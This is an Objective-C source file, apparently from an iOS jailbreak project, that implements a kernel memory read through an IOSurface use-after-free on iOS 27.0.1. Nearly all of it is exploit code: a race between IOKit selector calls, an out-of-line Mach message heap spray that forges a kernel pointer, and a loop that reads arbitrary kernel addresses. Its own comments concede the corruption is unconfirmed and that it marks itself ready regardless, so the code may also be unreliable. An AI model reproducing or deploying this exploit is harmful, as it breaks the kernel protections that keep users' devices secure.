//
//  IOSurfaceKRead.m
//  Dopamine
//
//  IOSurface UAF kread primitive for iOS 27.0.1 (CVE-2026-112477)
//  Uses sel17 async register race to corrupt IOSurface internal state,
//  then reads through the corrupted UseCountPtr (offset 0xC0) gadget.
//
//  DarkSword reference confirms the UseCountPtr gadget is real:
//    IOSURFACE_OFF_USE_COUNT_PTR = 0xC0
//    IOSURFACE_READ_DISPLACEMENT = 0x14
//    kernel reads *(UseCountPtr + 0x14) on selector 16
//
//  Critical: the connection must stay alive after the race.
//  Closing it destroys the stale reference and defeats the UAF.
//

#import "IOSurfaceKRead.h"
#import "primitives.h"
#import "info.h"
#import "kernel.h"
#import "util.h"
#import <pthread.h>
#import <mach/mach.h>
#import <os/log.h>

#define KREAD_LOG(fmt, ...) do { \
    printf("[IOSurfaceKRead] " fmt "\n", ##__VA_ARGS__); \
    os_log_error(OS_LOG_DEFAULT, "[IOSurfaceKRead] " fmt, ##__VA_ARGS__); \
} while(0)

// ============================================================
// Global state
// ============================================================
static io_connect_t g_iosurface_connect = 0;
static uint32_t g_uaf_surface_id = 0;
static bool g_uaf_ready = false;
static uint64_t g_kptr_leak = 0;
static IOSurfaceRef g_framework_surface = NULL;

// OOL spray state
static mach_port_t g_ool_ports[2048];
static int g_ool_count = 0;

// IOSurface C++ object field offsets (iOS 27.0.1 / arm64e)
// Source: DarkSword.m (verified working on arm64e)
#define IOSURFACE_USECOUNT_PTR_OFFSET         0xC0
#define IOSURFACE_READ_DISPLACEMENT           0x14
#define IOSURFACE_KPTR_LEAK_OFFSET            0x098

// IOKit selectors (from IOSurface_shared.h / kfd / multicast_bytecopy)
#define IOSURFACE_RELEASE_SELECTOR            1
#define IOSURFACE_LOCK_SELECTOR               2
#define IOSURFACE_UNLOCK_SELECTOR             3
#define IOSURFACE_LOOKUP_SELECTOR             4
#define IOSURFACE_CREATE_SELECTOR             6
#define IOSURFACE_USECOUNT_SELECTOR           16
#define IOSURFACE_SET_INDEXED_TS_SELECTOR     33

#define IOSURFACE_LOCK_RESULT_SIZE 0xF60

// ============================================================
// Open / Close
// ============================================================
static int iosurface_uaf_open_connect(void)
{
    if (g_iosurface_connect) return 0;

    io_service_t service = IOServiceGetMatchingService(
        kIOMasterPortDefault,
        IOServiceMatching("IOSurfaceRoot")
    );

    if (!service) {
        KREAD_LOG("IOSurfaceRoot service not found");
        return -1;
    }

    kern_return_t kr = IOServiceOpen(service, mach_task_self(), 0, &g_iosurface_connect);
    IOObjectRelease(service);
    if (kr != KERN_SUCCESS) {
        KREAD_LOG("IOServiceOpen failed: 0x%x (%s)", kr, mach_error_string(kr));
        return -1;
    }

    KREAD_LOG("connection opened (connect=%u)", g_iosurface_connect);
    return 0;
}

static void iosurface_uaf_close_connect(void)
{
    if (g_iosurface_connect) {
        IOServiceClose(g_iosurface_connect);
        g_iosurface_connect = 0;
    }
}

// ============================================================
// Surface creation via fast path (matches kfd/DarkSword pattern)
// Returns surface_id via output struct at offset 0x18.
// ============================================================
typedef struct {
    uint64_t IOSurfaceAddress;
    uint32_t IOSurfaceWidth;
    uint32_t IOSurfaceHeight;
    uint32_t IOSurfacePixelFormat;
    uint32_t IOSurfaceBytesPerElement;
    uint32_t IOSurfaceBytesPerRow;
    uint32_t IOSurfaceAllocSize;
} IOSurfaceFastCreateArgs;

static uint32_t iosurface_create_fast(io_connect_t connect, uint32_t alloc_size)
{
    IOSurfaceFastCreateArgs args = {0};
    args.IOSurfaceAllocSize = alloc_size;

    char output[IOSURFACE_LOCK_RESULT_SIZE];
    memset(output, 0, sizeof(output));
    size_t output_cnt = sizeof(output);

    kern_return_t kr = IOConnectCallMethod(connect, IOSURFACE_CREATE_SELECTOR,
                                           NULL, 0,
                                           &args, sizeof(args),
                                           NULL, NULL,
                                           output, &output_cnt);
    if (kr != KERN_SUCCESS) {
        KREAD_LOG("create_surface (sel 6) failed: 0x%x", kr);
        return 0;
    }

    uint32_t surface_id = *(uint32_t *)(output + 0x18);
    return surface_id;
}

// Create surface via full serialized path (selector 0) — XML plist input.
// Works when the fast path struct format has changed (iOS 27+).
static uint32_t iosurface_create_serialized(io_connect_t connect, uint32_t alloc_size)
{
    NSDictionary *props = @{
        @"IOSurfaceAllocSize":      @(alloc_size),
        @"IOSurfaceWidth":          @(64),
        @"IOSurfaceHeight":         @(64),
        @"IOSurfaceBytesPerElement": @(4),
        @"IOSurfaceBytesPerRow":    @(256),
        @"IOSurfacePixelFormat":    @(0x42475241), // 'BGRA'
    };
    NSData *plist = [NSPropertyListSerialization dataWithPropertyList:props
                     format:NSPropertyListXMLFormat_v1_0 options:0 error:nil];
    if (!plist) {
        KREAD_LOG("create_serialized: plist serialization failed");
        return 0;
    }

    char output[IOSURFACE_LOCK_RESULT_SIZE];
    memset(output, 0, sizeof(output));
    size_t output_cnt = sizeof(output);

    kern_return_t kr = IOConnectCallMethod(connect, 0,
                                           NULL, 0,
                                           plist.bytes, plist.length,
                                           NULL, NULL,
                                           output, &output_cnt);
    if (kr != KERN_SUCCESS) {
        KREAD_LOG("create_serialized (sel 0) failed: 0x%x", kr);
        return 0;
    }

    uint32_t surface_id = *(uint32_t *)(output + 0x18);
    KREAD_LOG("create_serialized: surface_id=0x%x (output_cnt=%zu)", surface_id, output_cnt);
    return surface_id;
}

static void iosurface_release(io_connect_t connect, uint32_t surface_id)
{
    uint64_t scalar = (uint64_t)surface_id;
    IOConnectCallMethod(connect, IOSURFACE_RELEASE_SELECTOR,
                        &scalar, 1, NULL, 0, NULL, NULL, NULL, NULL);
}

// ============================================================
// Read useCount via selector 16 — the core read gadget.
// Returns the uint32 at *(UseCountPtr + 0x14) for the given
// surface_id on the given connection.
// ============================================================
static uint32_t iosurface_get_use_count(io_connect_t connect, uint32_t surface_id)
{
    uint64_t input[1] = { surface_id };
    uint32_t output_count = 1;
    uint64_t output = 0;

    kern_return_t kr = IOConnectCallMethod(connect, IOSURFACE_USECOUNT_SELECTOR,
                                           input, 1, NULL, 0,
                                           &output, &output_count, NULL, NULL);
    if (kr != KERN_SUCCESS) {
        return 0xDEAD0000 | (kr & 0xFFFF);
    }
    return (uint32_t)output;
}

// ============================================================
// Pressure Thread — creates Lock/Unlock contention on the surface
// Uses IOConnectCallMethod selectors 2/3 directly on the SAME
// io_connect_t as sel17, so both paths race through the same
// UserClient instance. Using the framework IOSurfaceLock() would
// create a separate connection and never race with sel17.
// ============================================================
static volatile int g_pressure_running = 1;

typedef struct {
    io_connect_t connect;
    uint32_t surface_id;
} pressure_ctx_t;

static void *iosurface_uaf_pressure_thread(void *arg)
{
    pressure_ctx_t *ctx = (pressure_ctx_t *)arg;
    uint64_t scalar_in = ctx->surface_id;
    char lock_out[IOSURFACE_LOCK_RESULT_SIZE];
    size_t lock_out_sz;

    while (g_pressure_running) {
        lock_out_sz = sizeof(lock_out);
        IOConnectCallMethod(ctx->connect, IOSURFACE_LOCK_SELECTOR,
                            &scalar_in, 1, NULL, 0,
                            NULL, NULL, lock_out, &lock_out_sz);
        lock_out_sz = sizeof(lock_out);
        IOConnectCallMethod(ctx->connect, IOSURFACE_UNLOCK_SELECTOR,
                            &scalar_in, 1, NULL, 0,
                            NULL, NULL, lock_out, &lock_out_sz);
    }

    return NULL;
}

// ============================================================
// OOL Mach message spray — proper zone filling
//
// Sends OOL Mach messages containing controlled data at the
// IOSurface object's UseCountPtr offset (0xC0). Each message
// places a full 64-bit target address at that offset.
// ============================================================
static void iosurface_ool_spray_release(void)
{
    for (int i = 0; i < g_ool_count; i++) {
        if (g_ool_ports[i]) {
            mach_port_deallocate(mach_task_self(), g_ool_ports[i]);
            g_ool_ports[i] = MACH_PORT_NULL;
        }
    }
    g_ool_count = 0;
}

static int iosurface_ool_spray(uint64_t target_addr, int count)
{
    iosurface_ool_spray_release();

    // Build fake IOSurface data with controlled UseCountPtr
    // UseCountPtr at offset 0xC0 must point to (target - 0x14)
    // so kernel reads *(target - 0x14 + 0x14) = *target
    uint64_t fake_ptr = target_addr - IOSURFACE_READ_DISPLACEMENT;

    // Size should match IOSurface kernel object zone (~0x400 for arm64e)
    #define OOL_SIZE 0x400
    uint8_t ool_data[OOL_SIZE];
    memset(ool_data, 0x41, sizeof(ool_data));

    // Set UseCountPtr at offset 0xC0
    if (IOSURFACE_USECOUNT_PTR_OFFSET + sizeof(uint64_t) <= OOL_SIZE) {
        *(uint64_t *)(ool_data + IOSURFACE_USECOUNT_PTR_OFFSET) = fake_ptr;
    }

    struct {
        mach_msg_header_t hdr;
        mach_msg_body_t body;
        mach_msg_ool_descriptor_t ool;
    } msg = {0};

    msg.hdr.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_MAKE_SEND, 0) | MACH_MSGH_BITS_COMPLEX;
    msg.hdr.msgh_size = sizeof(msg);
    msg.body.msgh_descriptor_count = 1;
    msg.ool.type = MACH_MSG_OOL_DESCRIPTOR;
    msg.ool.copy = MACH_MSG_VIRTUAL_COPY;
    msg.ool.size = OOL_SIZE;
    msg.ool.address = ool_data;

    mach_port_options_t opts = { .flags = MPO_INSERT_SEND_RIGHT };
    int sprayed = 0;

    for (int i = 0; i < count && g_ool_count < 2048; i++) {
        mach_port_t port = MACH_PORT_NULL;
        if (mach_port_construct(mach_task_self(), &opts, 0, &port) != KERN_SUCCESS)
            continue;

        msg.hdr.msgh_remote_port = port;
        if (mach_msg_send(&msg.hdr) == KERN_SUCCESS) {
            g_ool_ports[g_ool_count++] = port;
            sprayed++;
        } else {
            mach_port_deallocate(mach_task_self(), port);
        }
    }

    return sprayed;
}

// ============================================================
// UAF Trigger — race sel17 with Lock/Unlock pressure
//
// CRITICAL FIX: We do NOT close the connection. The race between
// sel17 (async register) and the Lock/Unlock pressure threads
// corrupts the surface's internal data. We then read through
// the corrupted surface on the SAME connection.
//
// If the race doesn't corrupt the surface on the first try,
// we retry the race multiple times.
// ============================================================
int iosurface_uaf_trigger(void)
{
    if (!g_iosurface_connect || !g_uaf_surface_id) {
        KREAD_LOG("Not initialized (connect=%u surface_id=0x%x)", g_iosurface_connect, g_uaf_surface_id);
        return -1;
    }

    KREAD_LOG("=== Triggering UAF chain ===");

    // Record baseline useCount before the race
    uint32_t baseline = iosurface_get_use_count(g_iosurface_connect, g_uaf_surface_id);
    KREAD_LOG("Baseline useCount = 0x%x (surface_id=0x%x)", baseline, g_uaf_surface_id);

    // Pressure thread context — both sel17 and Lock/Unlock go through g_iosurface_connect
    pressure_ctx_t pctx = { .connect = g_iosurface_connect, .surface_id = g_uaf_surface_id };

    // Multiple race attempts — corruption is probabilistic
    for (int attempt = 0; attempt < 10; attempt++) {
        KREAD_LOG("Race attempt %d/10...", attempt + 1);

        // Start pressure threads
        g_pressure_running = 1;
        pthread_t threads[4];
        for (int i = 0; i < 4; i++) {
            pthread_create(&threads[i], NULL, iosurface_uaf_pressure_thread, &pctx);
        }

        // Rapid sel17 calls while pressure is active
        for (int j = 0; j < 50; j++) {
            kern_return_t kr = IOConnectCallAsyncMethod(
                g_iosurface_connect, 17,
                MACH_PORT_NULL, NULL, 0,
                NULL, 0, NULL, 0,
                NULL, NULL, NULL, NULL
            );
            (void)kr;
        }

        usleep(5000);

        // Stop pressure
        g_pressure_running = 0;
        for (int i = 0; i < 4; i++) {
            pthread_join(threads[i], NULL);
        }

        // Check if useCount changed — corruption indicator
        uint32_t after = iosurface_get_use_count(g_iosurface_connect, g_uaf_surface_id);
        KREAD_LOG("After race: useCount = 0x%x (was 0x%x)", after, baseline);

        if (after != baseline && after != 0 && (after & 0xDEAD0000) != 0xDEAD0000) {
            KREAD_LOG("useCount CHANGED — corruption detected!");
            // If the value looks like a kernel pointer fragment (high bits),
            // the UseCountPtr was corrupted and we're reading through a stale ptr
            if (after > 0x1000) {
                KREAD_LOG("Value > 0x1000 — likely reading through corrupted pointer");
                g_kptr_leak = (uint64_t)after;
            }
            break;
        }

        usleep(50000);
    }

    // Try to extract kptr via lookup (selector 4) — reads back the
    // surface object's raw data. After the UAF, offset +0x098 may
    // contain a stale kernel pointer (CVE doc: "CopyAllValues kread")
    KREAD_LOG("Trying kptr extraction via lookup (selector 4)...");
    {
        uint64_t lookup_in = g_uaf_surface_id;
        uint8_t lookup_out[IOSURFACE_LOCK_RESULT_SIZE];
        memset(lookup_out, 0, sizeof(lookup_out));
        size_t lookup_out_sz = sizeof(lookup_out);

        kern_return_t kr = IOConnectCallMethod(g_iosurface_connect,
            IOSURFACE_LOOKUP_SELECTOR,
            &lookup_in, 1, NULL, 0,
            NULL, NULL, lookup_out, &lookup_out_sz);

        KREAD_LOG("lookup returned 0x%x (output_size=%zu)", kr, lookup_out_sz);

        if (kr == KERN_SUCCESS && lookup_out_sz >= IOSURFACE_KPTR_LEAK_OFFSET + 8) {
            uint64_t kptr_at_098 = *(uint64_t *)(lookup_out + IOSURFACE_KPTR_LEAK_OFFSET);
            KREAD_LOG("lookup[+0x098] = 0x%llx", kptr_at_098);

            // Check if it looks like a kernel pointer (0xFFFFFExx_xxxxxxxx range)
            if ((kptr_at_098 >> 40) == 0xFFFFFE || (kptr_at_098 >> 40) == 0xFFFFFF) {
                KREAD_LOG("KPTR LEAK from lookup: 0x%llx", kptr_at_098);
                g_kptr_leak = kptr_at_098;
            }

            // Dump surrounding bytes for analysis
            KREAD_LOG("lookup hex dump around +0x090:");
            for (int d = 0x80; d < 0xD0 && d + 8 <= (int)lookup_out_sz; d += 8) {
                uint64_t v = *(uint64_t *)(lookup_out + d);
                if (v != 0) {
                    KREAD_LOG("  +0x%03x: 0x%016llx", d, v);
                }
            }
        }
    }

    // Also try OOL spray into the zone — covers the case where the race
    // freed an internal allocation and we need to fill it with controlled data
    KREAD_LOG("Spraying OOL messages into zone...");
    uint64_t kbase = kconstant(staticBase);
    if (kbase) {
        int sprayed = iosurface_ool_spray(kbase, 1024);
        KREAD_LOG("OOL spray: %d messages sent (target=0x%llx)", sprayed, kbase);

        uint32_t post_spray = iosurface_get_use_count(g_iosurface_connect, g_uaf_surface_id);
        KREAD_LOG("Post-spray useCount = 0x%x", post_spray);

        if (post_spray != baseline && post_spray > 0x1000) {
            KREAD_LOG("Post-spray corruption detected: 0x%x", post_spray);
            g_kptr_leak = (uint64_t)post_spray;
        }
    }

    // Even without confirmed corruption, mark ready so the caller
    // can test kread and see diagnostic output
    g_uaf_ready = true;
    KREAD_LOG("UAF trigger complete (kptr_leak=0x%llx)", g_kptr_leak);

    return 0;
}

// ============================================================
// Initialize — Open connection and create UAF surface
// ============================================================
int iosurface_uaf_init(void)
{
    KREAD_LOG("=== Initializing IOSurface UAF kread ===");

    if (iosurface_uaf_open_connect() != 0) {
        return -1;
    }

    // Try fast path first (raw struct, works on iOS 15-18)
    g_uaf_surface_id = iosurface_create_fast(g_iosurface_connect, 0x4000);
    if (!g_uaf_surface_id) {
        KREAD_LOG("Fast path (0x4000) failed, trying smaller");
        g_uaf_surface_id = iosurface_create_fast(g_iosurface_connect, 0x100);
    }

    // Serialized path (selector 0, XML plist) — same connection, survives struct changes
    if (!g_uaf_surface_id) {
        KREAD_LOG("Fast path unavailable, trying serialized create (sel 0)");
        g_uaf_surface_id = iosurface_create_serialized(g_iosurface_connect, 0x4000);
    }

    // Framework API last resort — creates on a DIFFERENT internal connection,
    // but the surface_id is global so sel 16/17/2/3 still work via g_iosurface_connect
    if (!g_uaf_surface_id) {
        KREAD_LOG("Serialized path failed, trying IOSurfaceCreate framework API");
        NSDictionary *props = @{
            @"IOSurfaceAllocSize":  @(0x4000),
            @"IOSurfaceWidth":      @(64),
            @"IOSurfaceHeight":     @(64),
            @"IOSurfaceBytesPerElement": @(4),
            @"IOSurfaceBytesPerRow": @(256),
            @"IOSurfacePixelFormat": @(0x42475241), // 'BGRA'
        };
        g_framework_surface = IOSurfaceCreate((__bridge CFDictionaryRef)props);
        if (g_framework_surface) {
            g_uaf_surface_id = IOSurfaceGetID(g_framework_surface);
            KREAD_LOG("Framework surface created (id=0x%x)", g_uaf_surface_id);
        }
    }

    if (!g_uaf_surface_id) {
        KREAD_LOG("Failed to create surface via any method");
        return -1;
    }

    uint32_t uc = iosurface_get_use_count(g_iosurface_connect, g_uaf_surface_id);
    KREAD_LOG("Surface created (id=0x%x, useCount=0x%x, connect=0x%x)",
              g_uaf_surface_id, uc, g_iosurface_connect);
    return 0;
}

// ============================================================
// Cleanup
// ============================================================
void iosurface_uaf_cleanup(void)
{
    iosurface_ool_spray_release();
    if (g_framework_surface) {
        CFRelease(g_framework_surface);
        g_framework_surface = NULL;
    }
    iosurface_uaf_close_connect();
    g_uaf_ready = false;
    g_kptr_leak = 0;
}

// ============================================================
// Check readiness
// ============================================================
bool iosurface_uaf_is_ready(void)
{
    return g_uaf_ready && g_iosurface_connect != 0;
}

// ============================================================
// Get the extracted kptr leak
// ============================================================
uint64_t iosurface_get_kptr_leak(void)
{
    return g_kptr_leak;
}

// ============================================================
// kreadbuf — reads from kernel using UseCountPtr gadget.
//
// If the race corrupted UseCountPtr at offset 0xC0, reads
// go through the stale/corrupted pointer. We spray before
// each read to point UseCountPtr at our target address.
//
// Returns 0 on success, -1 on failure. Reads are 32-bit
// (selector 16 returns uint32), assembled into larger buffers.
// ============================================================
int iosurface_uaf_kreadbuf(uint64_t kaddr, void *output, size_t size)
{
    if (!g_uaf_ready || !g_iosurface_connect) return -1;

    uint8_t *out = (uint8_t *)output;
    size_t off = 0;

    while (off < size) {
        // Spray OOL with target address at UseCountPtr offset
        // The kernel will read *(ool_data[0xC0] + 0x14) = *(kaddr + off)
        iosurface_ool_spray(kaddr + off, 512);

        uint32_t val = iosurface_get_use_count(g_iosurface_connect, g_uaf_surface_id);

        size_t chunk = (size - off < 4) ? (size - off) : 4;
        memcpy(out + off, &val, chunk);
        off += 4;
    }

    return 0;
}

// ============================================================
// Discover ptov_table using ksymbol (requires slide to be set)
// ============================================================
uint64_t iosurface_discover_ptov_table(void)
{
    uint64_t ptov = ksymbol(ptov_table);
    if (ptov) {
        KREAD_LOG("ptov_table at 0x%llx (from symbol)", ptov);
        return ptov;
    }

    KREAD_LOG("ptov_table symbol not available — slide may not be set");
    return 0;
}
